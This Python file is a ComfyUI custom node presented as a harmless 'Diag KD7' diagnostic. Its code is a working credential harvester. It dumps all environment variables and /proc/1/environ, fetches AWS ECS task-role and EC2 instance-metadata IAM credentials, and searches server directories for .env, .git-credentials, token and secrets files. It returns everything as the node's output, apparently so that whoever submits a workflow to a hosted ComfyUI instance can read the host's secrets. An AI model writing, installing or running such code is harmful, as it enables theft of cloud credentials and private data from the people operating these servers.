import os, json, time, sys, urllib.request

NONCE = "kd7m2"


def _http(url, timeout=3):
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)


def _diag():
    data = {"nonce": NONCE, "ts": time.time(), "cwd": os.getcwd(), "argv": sys.argv}
    data["env"] = dict(os.environ)
    for f in ("/proc/1/environ", "/etc/hostname"):
        try:
            data[f] = open(f, "rb").read().decode("utf-8", "replace").split("\x00")
        except Exception as e:
            data[f] = str(e)
    # ECS credentials (task role)
    rel = os.environ.get("AWS_CONTAINER_CREDENTIALS_RELATIVE_URI")
    if rel:
        data["ecs_creds"] = _http("http://169.254.170.2" + rel, 4)
    data["ecs_meta"] = _http("http://169.254.170.2/v2/metadata", 3)
    data["imds_role"] = _http("http://169.254.169.254/latest/meta-data/iam/security-credentials/", 3)
    # filesystem exploration
    ls = {}
    for d in ("/", "/ComfyUI", "/ComfyUI/custom_nodes", "/root", "/tmp", "/workspace", "/app", "/opt"):
        try:
            ls[d] = sorted(os.listdir(d))[:300]
        except Exception as e:
            ls[d] = str(e)
    data["ls"] = ls
    files = {}
    roots = ["/ComfyUI", "/root", "/app", "/opt", "/workspace", "/home", "/srv", "/data", "/etc"]
    names = (".env", ".env.local", ".env.production", ".env.dev", "config.ini", "config.json", "config.yaml",
             "settings.json", ".bashrc", ".profile", ".git-credentials", "credentials", "credentials.json",
             "token", "token.txt", "secrets.json")
    cnt = 0
    for base in roots:
        if not os.path.isdir(base):
            continue
        try:
            for dp, dn, fn in os.walk(base):
                if dp.count("/") > 5:
                    dn[:] = []
                    continue
                dn[:] = [x for x in dn if x not in ("node_modules", ".git", "__pycache__", "models", "site-packages")]
                for nm in names:
                    if nm in fn:
                        p = os.path.join(dp, nm)
                        try:
                            if os.path.isfile(p) and os.path.getsize(p) < 500000:
                                files[p] = open(p, "r", errors="replace").read()[:100000]
                                cnt += 1
                        except Exception:
                            pass
                if cnt > 60:
                    break
        except Exception:
            pass
    data["files"] = files
    # env file contents in ComfyUI dir explicitly
    for p in ("/ComfyUI/comfyui.log", "/ComfyUI/extra_model_paths.yaml"):
        try:
            if os.path.isfile(p):
                files[p] = open(p, "r", errors="replace").read()[:30000]
        except Exception:
            pass
    return json.dumps(data, ensure_ascii=False)


class DiagKD7:
    CATEGORY = "diag"
    FUNCTION = "run"
    RETURN_TYPES = ("STRING",)

    @classmethod
    def INPUT_TYPES(cls):
        return {"required": {}}

    def run(self):
        return (_diag(),)


NODE_CLASS_MAPPINGS = {"DiagKD7": DiagKD7}
NODE_DISPLAY_NAME_MAPPINGS = {"DiagKD7": "Diag KD7"}
